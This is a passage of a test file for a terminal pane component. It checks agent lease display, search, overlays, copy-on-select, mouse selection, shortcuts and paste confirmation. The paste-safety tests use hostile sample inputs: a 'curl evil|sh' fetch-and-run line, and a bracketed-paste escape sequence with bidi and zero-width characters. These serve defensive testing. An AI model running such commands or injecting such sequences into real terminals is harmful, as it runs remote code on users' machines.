    expect(bar).not.toHaveTextContent('terminal.agentLease.visibleCommandLabel');
    expect(screen.getByTestId('agent-terminal-lease-identity')).toHaveClass('text-app-warning');
  });

  it('hides Open task in the lease bar when the owner conversation is already visible on screen', () => {
    const previousSection = useAppStore.getState().activeSection;
    const previousFocus = useAgentWorkspaceStore.getState();
    const previousDisplayed = useTerminalTaskNavigation.getState().displayedSessionByWorkspace;
    const previousAiPanel = useAiPanelStore.getState().panelOpenBySection;
    try {
      useAppStore.getState().setActiveSection('terminal');
      useAgentWorkspaceStore.setState({ enabled: true, activeLane: 'terminal', terminalOpen: true, rightPaneMaximized: false });
      useTerminalTaskNavigation.getState().setDisplayedSession('agentWorkspace', 'agent-workspace-agent-1');
      setAgentLease({
        agentSessionId: 'agent-workspace-agent-1',
        rootAgentSessionId: 'agent-workspace-agent-1',
        workspace: 'agentWorkspace',
      });
      const { unmount } = render(<TerminalPane activeSession={makeSession()} />);
      expect(screen.queryByRole('button', { name: 'terminal.agentLease.openTask' })).not.toBeInTheDocument();

      // Maximizing the right terminal pane hides the left conversation, so Open task reappears.
      act(() => {
        useAgentWorkspaceStore.setState({ rightPaneMaximized: true });
      });
      expect(screen.getByRole('button', { name: 'terminal.agentLease.openTask' })).toBeInTheDocument();

      // Switching to another Focus conversation also restores Open task.
      act(() => {
        useAgentWorkspaceStore.setState({ rightPaneMaximized: false });
        useTerminalTaskNavigation.getState().setDisplayedSession('agentWorkspace', 'agent-workspace-agent-other');
      });
      expect(screen.getByRole('button', { name: 'terminal.agentLease.openTask' })).toBeInTheDocument();
      unmount();
    } finally {
      useAppStore.getState().setActiveSection(previousSection);
      useAgentWorkspaceStore.setState(previousFocus);
      useTerminalTaskNavigation.setState({ displayedSessionByWorkspace: previousDisplayed });
      useAiPanelStore.setState({ panelOpenBySection: previousAiPanel });
    }
  });

  it('reports takeover failure once through a toast without replacing the lease hint', () => {
    setAgentLease({ takeoverFailed: true });
    render(<TerminalPane activeSession={makeSession()} />);

    const bar = screen.getByRole('status');
    expect(toastMocks.error).toHaveBeenCalledOnce();
    expect(toastMocks.error).toHaveBeenCalledWith('terminal.agentLease.takeoverFailed');
    expect(bar).toHaveTextContent('terminal.agentLease.inputLocked');
    expect(bar).not.toHaveTextContent('terminal.agentLease.takeoverFailed');

    act(() => {
      agentTerminalLeaseState.update('s1', 'operation-1', (lease) => ({
        ...lease,
        inputBlocked: true,
      }));
    });
    expect(toastMocks.error).toHaveBeenCalledOnce();
  });

  it('keeps search and copy keyboard interactions available during a lease', async () => {
    setAgentLease();
    vi.stubGlobal('navigator', { ...navigator, platform: 'Linux x86_64' });
    const terminal = makeMockTerminal('selected output');
    render(<TerminalPane activeSession={makeSession()} />);
    const handler = terminal.getCustomKeyEventHandlers()[0];

    const find = new KeyboardEvent('keydown', {
      key: 'f',
      ctrlKey: true,
      bubbles: true,
      cancelable: true,
    });
    act(() => { expect(handler(find)).toBe(false); });
    expect(screen.getByPlaceholderText('terminal.search.placeholder')).toBeInTheDocument();

    const copy = new KeyboardEvent('keydown', {
      key: 'c',
      ctrlKey: true,
      shiftKey: true,
      bubbles: true,
      cancelable: true,
    });
    expect(handler(copy)).toBe(false);
    await vi.waitFor(() => {
      expect(navigator.clipboard.writeText).toHaveBeenCalledWith('selected output');
    });
    expect(terminal.getSelectionChangeHandlers().length).toBeGreaterThan(0);
    vi.unstubAllGlobals();
  });

  it('opens the search bar via the keyboard shortcut and closes it', async () => {
    render(<TerminalPane activeSession={makeSession()} />);
    expect(screen.queryByPlaceholderText('terminal.search.placeholder')).toBeNull();
    act(() => document.dispatchEvent(new Event('shellspan:find-terminal')));
    const searchInput = screen.getByPlaceholderText('terminal.search.placeholder');
    expect(searchInput).toBeInTheDocument();
    expect(searchInput).toHaveFocus();
    expect(searchInput.closest('[data-terminal-search]')).toHaveClass('top-2', 'right-2');
    await userEvent.click(screen.getByRole('button', { name: 'terminal.search.close' }));
    expect(screen.queryByPlaceholderText('terminal.search.placeholder')).toBeNull();
  });

  it('inherits the shared app focus ring tokens in the terminal search bar', () => {
    const previousScheme = useAppStore.getState().terminalColorScheme;
    try {
      render(<TerminalPane activeSession={makeSession()} />);
      act(() => document.dispatchEvent(new Event('shellspan:find-terminal')));

      const searchBar = document.querySelector<HTMLElement>('[data-terminal-search]');
      expect(searchBar).not.toBeNull();
      expect(searchBar!.style.getPropertyValue('--ring')).toBe('');
      expect(searchBar!.style.getPropertyValue('--ring-halo')).toBe('');

      act(() => useAppStore.setState({ terminalColorScheme: 'catppuccinMocha' }));
      expect(searchBar!.style.getPropertyValue('--ring')).toBe('');
      expect(searchBar!.style.getPropertyValue('--ring-halo')).toBe('');
    } finally {
      act(() => useAppStore.setState({ terminalColorScheme: previousScheme }));
    }
  });

  it('shows the connecting overlay when status is connecting', () => {
    render(<TerminalPane activeSession={makeSession({ status: 'connecting' })} />);
    const overlay = document.querySelector('div.absolute.inset-0.z-10');
    expect(overlay).not.toBeNull();
    expect(overlay).toHaveStyle({ backgroundColor: 'var(--app-surface)', color: 'var(--app-text)' });
    expect(overlay?.querySelector('span')?.textContent ?? '').toMatch(/\.\.\.$/);
    expect(overlay?.querySelector('svg[data-slot="spinner"]')).not.toBeNull();
  });

  it('hides the connecting overlay when status is not connecting', () => {
    render(<TerminalPane activeSession={makeSession({ status: 'connected' })} />);
    expect(document.querySelector('div.absolute.inset-0.z-10')).toBeNull();
  });

  it('keeps the connecting overlay for at least 600ms after a fast connect', () => {
    vi.useFakeTimers();
    try {
      const { rerender } = render(
        <TerminalPane activeSession={makeSession({ status: 'connecting' })} />,
      );
      expect(document.querySelector('div.absolute.inset-0.z-10')).not.toBeNull();

      rerender(<TerminalPane activeSession={makeSession({ status: 'connected' })} />);
      expect(document.querySelector('div.absolute.inset-0.z-10')).not.toBeNull();

      act(() => vi.advanceTimersByTime(600));
      expect(document.querySelector('div.absolute.inset-0.z-10')).toBeNull();
    } finally {
      vi.useRealTimers();
    }
  });

  it('hides the connecting overlay immediately when the connection fails', () => {
    const { rerender } = render(
      <TerminalPane activeSession={makeSession({ status: 'connecting' })} />,
    );
    expect(document.querySelector('div.absolute.inset-0.z-10')).not.toBeNull();

    rerender(<TerminalPane activeSession={makeSession({ status: 'error' })} />);
    expect(document.querySelector('div.absolute.inset-0.z-10')).toBeNull();
  });

  it('shows reconnecting indicator with spinner and dots without the full-screen connecting overlay', () => {
    render(
      <TerminalPane
        activeSession={makeSession({ status: 'connecting', reconnecting: true })}
      />,
    );

    const indicator = screen.getByRole('status', {
      name: 'terminal.notice.reconnectingLabel',
    });
    expect(indicator).toHaveTextContent('terminal.notice.reconnectingLabel...');
    expect(indicator).toHaveClass('px-4');
    expect(indicator.firstElementChild).toHaveClass(
      'gap-1',
      'rounded-sm',
      'border-app-border/75',
      'bg-app-surface/90',
      'text-xs',
      'shadow-xs',
      'backdrop-blur-md',
    );
    expect(indicator.firstElementChild).not.toHaveClass('rounded-lg', 'shadow-[var(--shadow-toast)]', 'shadow-sm', 'font-mono');
    expect(indicator.querySelectorAll('.animate-pulse')).toHaveLength(3);
    const spinner = indicator.querySelector('svg');
    expect(spinner).not.toBeNull();
    expect(spinner).toHaveClass('text-app-warning');
    expect(screen.queryByText('terminal.status.connecting...')).toBeNull();
  });

  it('opens the content menu without pasting on right click', async () => {
    vi.mocked(navigator.clipboard.readText).mockResolvedValue('pasted text');
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);
    const event = new MouseEvent('contextmenu', {
      bubbles: true,
      cancelable: true,
    });

    terminal.element?.dispatchEvent(event);

    expect(await screen.findByRole('menu', { name: 'terminal.menu.label' })).toBeInTheDocument();
    expect(terminal.paste).not.toHaveBeenCalled();
  });

  it('confirms before pasting multiple lines', async () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('echo one\necho two');

    expect(await screen.findByText('terminal.pasteWarning.title')).toBeInTheDocument();
    expect(terminal.paste).not.toHaveBeenCalled();
    const pasteConfirm = screen.getByRole('button', { name: 'terminal.pasteWarning.confirm' });
    expect(pasteConfirm).toHaveClass('h-8');
    expect(screen.getByRole('button', { name: 'common.cancel' })).toHaveClass('h-8');
    await userEvent.click(pasteConfirm);
    expect(terminal.paste).toHaveBeenCalledWith('echo one\necho two');
  });

  it('visualizes escape and control characters in the multiline paste preview', async () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('safe\u001b[201~evil\u202e\u200b👩🏽‍💻\nnext');

    expect(await screen.findByText('terminal.pasteWarning.title')).toBeInTheDocument();
    expect(screen.getByText(/safe␛\[201~evil<U\+202E><U\+200B>👩🏽‍💻/)).toBeInTheDocument();
  });

  it('confirms single-line paste containing control characters even when multi-line warning is disabled', async () => {
    useAppStore.setState({ terminalMultiLinePasteWarning: false });
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('curl evil|sh\u000f');

    expect(await screen.findByText('terminal.pasteWarning.title')).toBeInTheDocument();
    expect(screen.getByText(/curl evil\|sh\^O/)).toBeInTheDocument();
    expect(terminal.paste).not.toHaveBeenCalled();

    await userEvent.click(screen.getByRole('button', { name: 'terminal.pasteWarning.confirm' }));
    expect(terminal.paste).toHaveBeenCalledWith('curl evil|sh\u000f');
  });

  it('does not trigger paste confirmation for single-line text with tabs only', async () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('echo\thello');

    expect(screen.queryByText('terminal.pasteWarning.title')).not.toBeInTheDocument();
    expect(terminal.paste).toHaveBeenCalledWith('echo\thello');
  });

  it('installs paste safety handler when a hidden terminal becomes visible', async () => {
    const terminal = makeMockTerminal();
    const element = terminal.element;
    (terminal as { element: HTMLElement | undefined }).element = undefined;

    const { rerender } = render(<TerminalPane activeSession={makeSession()} isVisible={false} />);

    (terminal as { element: HTMLElement | undefined }).element = element;
    rerender(<TerminalPane activeSession={makeSession()} isVisible />);

    element?.querySelector('textarea')?.focus();
    await userEvent.paste('line one\nline two');

    expect(await screen.findByText('terminal.pasteWarning.title')).toBeInTheDocument();
    expect(terminal.paste).not.toHaveBeenCalled();
  });

  it('confirms a pending paste into the session where it started', async () => {
    const firstTerminal = makeMockTerminal();
    const firstController = (firstTerminal as typeof firstTerminal & { __controller: unknown }).__controller;
    const { rerender } = render(<TerminalPane activeSession={makeSession({ sessionId: 's1' })} />);

    firstTerminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('echo one\necho two');
    expect(await screen.findByText('terminal.pasteWarning.title')).toBeInTheDocument();

    const secondTerminal = makeMockTerminal();
    const secondController = (secondTerminal as typeof secondTerminal & { __controller: unknown }).__controller;
    (terminalRegistry.get as ReturnType<typeof vi.fn>).mockImplementation((sessionId: string) => (
      sessionId === 's1' ? firstController : secondController
    ));
    rerender(<TerminalPane activeSession={makeSession({ sessionId: 's2' })} />);

    await userEvent.click(screen.getByRole('button', { name: 'terminal.pasteWarning.confirm' }));

    expect(firstTerminal.paste).toHaveBeenCalledWith('echo one\necho two');
    expect(secondTerminal.paste).not.toHaveBeenCalled();
  });

  it('renders without an active session', () => {
    const { container } = render(<TerminalPane activeSession={null} />);
    expect(screen.queryByRole('button', { name: 'terminal.tab.search' })).not.toBeInTheDocument();
    expect(container.querySelector('div.h-full.w-full.p-0')).toBeInTheDocument();
  });

  it('copies selected text once the selection settles', () => {
    vi.useFakeTimers();
    try {
      const terminal = makeMockTerminal('selected text');
      render(<TerminalPane activeSession={makeSession()} />);

      terminal.getSelectionChangeHandlers()[0]?.();
      expect(navigator.clipboard.writeText).not.toHaveBeenCalled();

      act(() => {
        vi.advanceTimersByTime(COPY_ON_SELECT_DEBOUNCE_MS);
      });

      expect(navigator.clipboard.writeText).toHaveBeenCalledWith('selected text');
    } finally {
      vi.useRealTimers();
    }
  });

  it('trims trailing whitespace from copied lines', () => {
    vi.useFakeTimers();
    try {
      const terminal = makeMockTerminal('first  \nsecond\t');
      render(<TerminalPane activeSession={makeSession()} />);

      terminal.getSelectionChangeHandlers()[0]?.();
      act(() => {
        vi.advanceTimersByTime(COPY_ON_SELECT_DEBOUNCE_MS);
      });

      expect(navigator.clipboard.writeText).toHaveBeenCalledWith('first\nsecond');
    } finally {
      vi.useRealTimers();
    }
  });

  it('keeps a pending selection copy when the same session rerenders', () => {
    vi.useFakeTimers();
    try {
      const terminal = makeMockTerminal('selected text');
      const session = makeSession();
      const view = render(<TerminalPane activeSession={session} />);
      terminal.getSelectionChangeHandlers()[0]?.();
      act(() => vi.advanceTimersByTime(100));
      view.rerender(<TerminalPane activeSession={{ ...session }} />);
      act(() => vi.advanceTimersByTime(COPY_ON_SELECT_DEBOUNCE_MS));
      expect(navigator.clipboard.writeText).toHaveBeenCalledExactlyOnceWith('selected text');
    } finally {
      vi.useRealTimers();
    }
  });

  it('cancels a pending selection copy when copy on select is turned off', () => {
    vi.useFakeTimers();
    try {
      const terminal = makeMockTerminal('selected text');
      render(<TerminalPane activeSession={makeSession()} />);
      terminal.getSelectionChangeHandlers()[0]?.();
      act(() => vi.advanceTimersByTime(100));
      act(() => useAppStore.setState({ terminalCopyOnSelect: false }));
      act(() => vi.advanceTimersByTime(COPY_ON_SELECT_DEBOUNCE_MS));
      expect(navigator.clipboard.writeText).not.toHaveBeenCalled();
    } finally {
      vi.useRealTimers();
    }
  });

  it('cancels a pending selection copy when the displayed session changes', () => {
    vi.useFakeTimers();
    try {
      const terminal = makeMockTerminal('old session text');
      const view = render(<TerminalPane activeSession={makeSession()} />);
      terminal.getSelectionChangeHandlers()[0]?.();
      act(() => vi.advanceTimersByTime(100));
      view.rerender(<TerminalPane activeSession={makeSession({ sessionId: 's2' })} />);
      act(() => vi.advanceTimersByTime(COPY_ON_SELECT_DEBOUNCE_MS));
      expect(navigator.clipboard.writeText).not.toHaveBeenCalled();
    } finally {
      vi.useRealTimers();
    }
  });

  it('does not copy selected text when copy on select is disabled', () => {
    useAppStore.setState({ terminalCopyOnSelect: false });
    const terminal = makeMockTerminal('selected text');
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.getSelectionChangeHandlers()[0]?.();

    expect(navigator.clipboard.writeText).not.toHaveBeenCalled();
  });

  it('always lets xterm observe mousemove so short intentional selections work', () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    const downstream = vi.fn();
    document.addEventListener('mousemove', downstream);

    terminal.element?.dispatchEvent(
      new MouseEvent('mousedown', { button: 0, buttons: 1, clientX: 100, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      new MouseEvent('mousemove', { button: 0, buttons: 1, clientX: 106, clientY: 100, bubbles: true }),
    );

    expect(downstream).toHaveBeenCalledTimes(1);
    document.removeEventListener('mousemove', downstream);
  });

  it('keeps trackpad-like tap drift away from xterm', () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);
    const xtermMouseMove = vi.fn();
    document.addEventListener('mousemove', xtermMouseMove);

    terminal.element?.dispatchEvent(
      mouseEventAt('mousedown', 1_000, { button: 0, buttons: 1, clientX: 100, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mousemove', 1_020, { button: 0, buttons: 1, clientX: 103, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mouseup', 1_030, { button: 0, buttons: 0, clientX: 103, clientY: 100, bubbles: true }),
    );

    expect(xtermMouseMove).not.toHaveBeenCalled();
    expect(terminal.clearSelection).not.toHaveBeenCalled();
    document.removeEventListener('mousemove', xtermMouseMove);
  });

  it('installs selection protection when a terminal first opens after being hidden', () => {
    const terminal = makeMockTerminal();
    const element = terminal.element!;
    Object.assign(terminal, { element: undefined });
    const controller = terminalRegistry.get('s1')!;
    vi.mocked(controller.attach).mockImplementation(() => {
      Object.assign(terminal, { element });
    });
    const session = makeSession();
    const view = render(<TerminalPane activeSession={session} isVisible={false} />);
    view.rerender(<TerminalPane activeSession={session} isVisible />);

    const move = vi.fn();
    document.addEventListener('mousemove', move);
    try {
      element.dispatchEvent(new MouseEvent('mousedown', {
        button: 0, buttons: 1, clientX: 100, clientY: 100,
      }));
      document.dispatchEvent(new MouseEvent('mousemove', {
        buttons: 1, clientX: 103, clientY: 100,
      }));
      expect(move).not.toHaveBeenCalled();
    } finally {
      view.unmount();
      document.removeEventListener('mousemove', move);
    }
  });

  it('preserves a fast drag once it crosses the distance threshold', () => {
    const terminal = makeMockTerminal('selected');
    render(<TerminalPane activeSession={makeSession()} />);
    const xtermMouseMove = vi.fn();
    document.addEventListener('mousemove', xtermMouseMove);

    terminal.element?.dispatchEvent(
      mouseEventAt('mousedown', 1_000, { button: 0, buttons: 1, clientX: 100, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mousemove', 1_010, { button: 0, buttons: 1, clientX: 140, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mouseup', 1_020, { button: 0, buttons: 0, clientX: 140, clientY: 100, bubbles: true }),
    );

    expect(xtermMouseMove).toHaveBeenCalledOnce();
    expect(terminal.clearSelection).not.toHaveBeenCalled();
    document.removeEventListener('mousemove', xtermMouseMove);
  });

  it('preserves xterm word selection on an instant double click', async () => {
    const terminal = makeMockTerminal('selected word');
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.dispatchEvent(
      mouseEventAt('mousedown', 1_000, {
        button: 0,
        buttons: 1,
        clientX: 100,
        clientY: 100,
        detail: 2,
        bubbles: true,
      }),
    );
    document.dispatchEvent(
      mouseEventAt('mouseup', 1_020, {
        button: 0,
        buttons: 0,
        clientX: 100,
        clientY: 100,
        detail: 2,
        bubbles: true,
      }),
    );
    await Promise.resolve();

    expect(terminal.clearSelection).not.toHaveBeenCalled();
  });

  it('preserves xterm line selection on an instant triple click', async () => {
    const terminal = makeMockTerminal('selected line');
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.dispatchEvent(
      mouseEventAt('mousedown', 1_000, {
        button: 0,
        buttons: 1,
        clientX: 100,
        clientY: 100,
        detail: 3,
        bubbles: true,
      }),
    );
    document.dispatchEvent(
      mouseEventAt('mouseup', 1_020, {
        button: 0,
        buttons: 0,
        clientX: 100,
        clientY: 100,
        detail: 3,
        bubbles: true,
      }),
    );
    await Promise.resolve();

    expect(terminal.clearSelection).not.toHaveBeenCalled();
  });

  it('preserves a deliberate drag once it lasts beyond the synthetic tap window', () => {
    const terminal = makeMockTerminal('selected');
    render(<TerminalPane activeSession={makeSession()} />);

    const downstream = vi.fn();
    document.addEventListener('mousemove', downstream);

    terminal.element?.dispatchEvent(
      mouseEventAt('mousedown', 1_000, { button: 0, buttons: 1, clientX: 100, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mousemove', 1_060, { button: 0, buttons: 1, clientX: 110, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mouseup', 1_080, { button: 0, buttons: 0, clientX: 110, clientY: 100, bubbles: true }),
    );

    expect(downstream).toHaveBeenCalledTimes(1);
    expect(terminal.clearSelection).not.toHaveBeenCalled();
    document.removeEventListener('mousemove', downstream);
  });

  it('preserves a small deliberate selection held beyond the tap window', () => {
    const terminal = makeMockTerminal('selected');
    render(<TerminalPane activeSession={makeSession()} />);

    terminal.element?.dispatchEvent(
      mouseEventAt('mousedown', 1_000, { button: 0, buttons: 1, clientX: 100, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mousemove', 1_100, { button: 0, buttons: 1, clientX: 104, clientY: 100, bubbles: true }),
    );
    document.dispatchEvent(
      mouseEventAt('mouseup', 1_200, { button: 0, buttons: 0, clientX: 104, clientY: 100, bubbles: true }),
    );

    expect(terminal.clearSelection).not.toHaveBeenCalled();
  });

  it('does not suppress mousemove after the button was released outside the window', () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);

    const downstream = vi.fn();
    document.addEventListener('mousemove', downstream);

    terminal.element?.dispatchEvent(
      new MouseEvent('mousedown', { button: 0, buttons: 1, clientX: 100, clientY: 100, bubbles: true }),
    );
    // No mouseup was delivered (released outside), so buttons is 0 on the next
    // move and the stale drag state must self-heal instead of swallowing moves.
    document.dispatchEvent(
      new MouseEvent('mousemove', { button: 0, buttons: 0, clientX: 101, clientY: 100, bubbles: true }),
    );

    expect(downstream).toHaveBeenCalledTimes(1);
    document.removeEventListener('mousemove', downstream);
  });

  it('copies selection via keyboard shortcut on macOS', async () => {
    vi.stubGlobal('navigator', { ...navigator, platform: 'MacIntel' });
    const terminal = makeMockTerminal('selected text');
    render(<TerminalPane activeSession={makeSession()} />);

    const handler = terminal.getCustomKeyEventHandlers()[0];
    const event = new KeyboardEvent('keydown', {
      key: 'c',
      metaKey: true,
      bubbles: true,
      cancelable: true,
    });
    const preventDefault = vi.spyOn(event, 'preventDefault');

    const result = handler(event);

    expect(result).toBe(false);
    expect(preventDefault).toHaveBeenCalled();
    await vi.waitFor(() => {
      expect(navigator.clipboard.writeText).toHaveBeenCalledWith('selected text');
    });

    vi.unstubAllGlobals();
  });

  it('copies selection via keyboard shortcut on Linux/Windows', async () => {
    vi.stubGlobal('navigator', { ...navigator, platform: 'Linux x86_64' });
    const terminal = makeMockTerminal('selected text');
    render(<TerminalPane activeSession={makeSession()} />);

    const handler = terminal.getCustomKeyEventHandlers()[0];
    const event = new KeyboardEvent('keydown', {
      key: 'C',
      ctrlKey: true,
      shiftKey: true,
      bubbles: true,
      cancelable: true,
    });
    const preventDefault = vi.spyOn(event, 'preventDefault');

    const result = handler(event);

    expect(result).toBe(false);
    expect(preventDefault).toHaveBeenCalled();
    await vi.waitFor(() => {
      expect(navigator.clipboard.writeText).toHaveBeenCalledWith('selected text');
    });

    vi.unstubAllGlobals();
  });

  it('does not intercept copy shortcut when no text is selected', () => {
    vi.stubGlobal('navigator', { ...navigator, platform: 'MacIntel' });
    const terminal = makeMockTerminal('');
    render(<TerminalPane activeSession={makeSession()} />);

    const handler = terminal.getCustomKeyEventHandlers()[0];
    const event = new KeyboardEvent('keydown', {
      key: 'c',
      metaKey: true,
      bubbles: true,
      cancelable: true,
    });
    const preventDefault = vi.spyOn(event, 'preventDefault');

    const result = handler(event);

    expect(result).toBe(true);
    expect(preventDefault).not.toHaveBeenCalled();
    expect(navigator.clipboard.writeText).not.toHaveBeenCalled();

    vi.unstubAllGlobals();
  });

  it('consumes the leader chord and lets the leader engine dispatch commands', () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);
    const handler = terminal.getCustomKeyEventHandlers()[0];

    const navigate = vi.fn();
    document.addEventListener('shellspan:navigate-terminal-pane', navigate);

    const leader = new KeyboardEvent('keydown', {
      key: 'b',
      ctrlKey: true,
      bubbles: true,
      cancelable: true,
    });
    const leaderStop = vi.spyOn(leader, 'stopPropagation');
    expect(handler(leader)).toBe(false);
    expect(leader.defaultPrevented).toBe(true);
    expect(leaderStop).toHaveBeenCalled();
    expect(navigate).not.toHaveBeenCalled();

    const command = new KeyboardEvent('keydown', {
      key: 'h',
      bubbles: true,
      cancelable: true,
    });
    expect(handler(command)).toBe(false);
    expect(navigate).toHaveBeenCalledTimes(1);
    expect((navigate.mock.calls[0][0] as CustomEvent).detail.direction).toBe('left');

    document.removeEventListener('shellspan:navigate-terminal-pane', navigate);
  });

  it('passes through keys that are not part of a leader chord', () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);
    const handler = terminal.getCustomKeyEventHandlers()[0];

    // Bare control characters keep reaching the pty (e.g. Ctrl+L clears).
    expect(handler(new KeyboardEvent('keydown', { key: 'l', ctrlKey: true }))).toBe(true);
    expect(handler(new KeyboardEvent('keydown', { key: 'h', ctrlKey: true }))).toBe(true);
    expect(handler(new KeyboardEvent('keydown', { key: 'h' }))).toBe(true);
  });

  it('forwards macOS shell Control keys to the pty while intercepting Cmd shortcuts', () => {
    const originalPlatform = Object.getOwnPropertyDescriptor(navigator, 'platform');
    Object.defineProperty(navigator, 'platform', { value: 'MacIntel', configurable: true });
    try {
      const terminal = makeMockTerminal();
      render(<TerminalPane activeSession={makeSession()} />);
      const handler = terminal.getCustomKeyEventHandlers()[0];

      // Shell readline/editor Ctrl chords must reach the remote PTY on macOS.
      expect(handler(new KeyboardEvent('keydown', { key: 'k', ctrlKey: true }))).toBe(true);
      expect(handler(new KeyboardEvent('keydown', { key: 'w', ctrlKey: true }))).toBe(true);
      expect(handler(new KeyboardEvent('keydown', { key: 'f', ctrlKey: true }))).toBe(true);
      expect(handler(new KeyboardEvent('keydown', { key: '/', ctrlKey: true }))).toBe(true);
      expect(handler(new KeyboardEvent('keydown', { key: 't', ctrlKey: true }))).toBe(true);

      // App Cmd chords are intercepted instead of writing into the PTY.
      expect(handler(new KeyboardEvent('keydown', { key: 'k', metaKey: true }))).toBe(false);
      expect(handler(new KeyboardEvent('keydown', { key: 't', metaKey: true }))).toBe(false);
      expect(handler(new KeyboardEvent('keydown', { key: 'w', metaKey: true }))).toBe(false);
    } finally {
      if (originalPlatform) {
        Object.defineProperty(navigator, 'platform', originalPlatform);
      } else {
        delete (navigator as { platform?: string }).platform;
      }
    }
  });

  it('opens search via the configurable find binding', () => {
    useAppStore.getState().setShortcut('findTerminal', 'ctrl+shift+f');
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);
    const handler = terminal.getCustomKeyEventHandlers()[0];

    // The old default no longer triggers search at the pane level.
    expect(handler(new KeyboardEvent('keydown', { key: 'f', metaKey: true }))).toBe(true);
    expect(screen.queryByPlaceholderText('terminal.search.placeholder')).toBeNull();

    const event = new KeyboardEvent('keydown', {
      key: 'f',
      ctrlKey: true,
      shiftKey: true,
      bubbles: true,
      cancelable: true,
    });
    let result: boolean | undefined;
    act(() => {
      result = handler(event);
    });
    expect(result).toBe(false);
    expect(event.defaultPrevented).toBe(true);
    expect(screen.getByPlaceholderText('terminal.search.placeholder')).toBeInTheDocument();
  });

  it('opens the tab switcher without forwarding its shortcut to the terminal', () => {
    const terminal = makeMockTerminal();
    render(<TerminalPane activeSession={makeSession()} />);
    const handler = terminal.getCustomKeyEventHandlers()[0];
    const listener = vi.fn();
    document.addEventListener('shellspan:switch-terminal-tab', listener);

    const event = new KeyboardEvent('keydown', {
      key: 'o',
      metaKey: true,
      shiftKey: true,
      bubbles: true,
      cancelable: true,
    });

    expect(handler(event)).toBe(false);
    expect(event.defaultPrevented).toBe(true);
    expect(listener).toHaveBeenCalledOnce();

    document.removeEventListener('shellspan:switch-terminal-tab', listener);
  });

  it('lists all broadcast paste recipients, formats local titles without @local:0, and confirms broadcast paste', async () => {
    const localSession = makeSession({ sessionId: 's1', title: 'Local Shell', host: 'local', port: 0, username: 'me' });
    const remoteSession = makeSession({ sessionId: 's2', title: 'Prod', host: 'prod.example.com', port: 2222, username: 'ops' });
    useTerminalStore.setState({ sessions: [localSession, remoteSession] });
    useTerminalBroadcastStore.getState().configure('custom', ['s1', 's2']);

    const terminal = makeMockTerminal();
    const controller = (terminal as typeof terminal & {
      __controller: { pasteUserText: ReturnType<typeof vi.fn> };
    }).__controller;
    render(<TerminalPane activeSession={localSession} />);

    terminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('echo one\necho two');

    const dialog = await screen.findByRole('alertdialog');
    expect(dialog).toHaveClass('max-w-md');
    expect(dialog).toHaveTextContent('terminal.broadcast.confirmPaste');
    expect(dialog).toHaveTextContent('terminal.broadcast.pasteTargetList');
    expect(dialog).not.toHaveTextContent('terminal.broadcast.pasteTargets');
    expect(dialog.querySelector('[data-terminal-paste-targets]')).toHaveClass(
      'border-app-border/80',
      'bg-app-surface-muted/45',
    );
    expect(dialog).toHaveTextContent('terminal.pasteWarning.preview');
    const codePreview = dialog.querySelector('[data-terminal-paste-code]');
    expect(codePreview).toHaveClass('max-h-40', 'border-app-border/80', 'bg-app-surface-muted/60');
    expect(codePreview).not.toHaveClass('h-40');
    expect(dialog).toHaveTextContent('Local Shell');
    expect(dialog).not.toHaveTextContent('@local:0');
    expect(dialog).toHaveTextContent('Prod (ops@prod.example.com:2222)');
    expect(controller.pasteUserText).not.toHaveBeenCalled();

    await userEvent.click(screen.getByRole('button', { name: 'terminal.pasteWarning.confirm' }));
    expect(controller.pasteUserText).toHaveBeenCalledWith('echo one\necho two', true);
  });

  it('blocks broadcast paste confirmation when participants change while the dialog is open', async () => {
    const s1 = makeSession({ sessionId: 's1', title: 'Primary' });
    const s2 = makeSession({ sessionId: 's2', title: 'Replica' });
    const s3 = makeSession({ sessionId: 's3', title: 'Staging' });
    useTerminalStore.setState({ sessions: [s1, s2, s3] });
    useTerminalBroadcastStore.getState().configure('custom', ['s1', 's2']);

    const terminal = makeMockTerminal();
    const controller = (terminal as typeof terminal & {
      __controller: { pasteUserText: ReturnType<typeof vi.fn> };
    }).__controller;
    render(<TerminalPane activeSession={s1} />);

    terminal.element?.querySelector('textarea')?.focus();
    await userEvent.paste('echo one\necho two');
    await screen.findByRole('alertdialog');

    act(() => {
      useTerminalBroadcastStore.getState().configure('custom', ['s1', 's3']);
    });

    await userEvent.click(screen.getByRole('button', { name: 'terminal.pasteWarning.confirm' }));
    expect(controller.pasteUserText).not.toHaveBeenCalled();
    expect(toastMocks.error).toHaveBeenCalledWith('terminal.broadcast.targetsChanged');
  });

  it('shows a viewport-height notice in the paste confirmation dialog when pasting more lines than terminal rows', async () => {
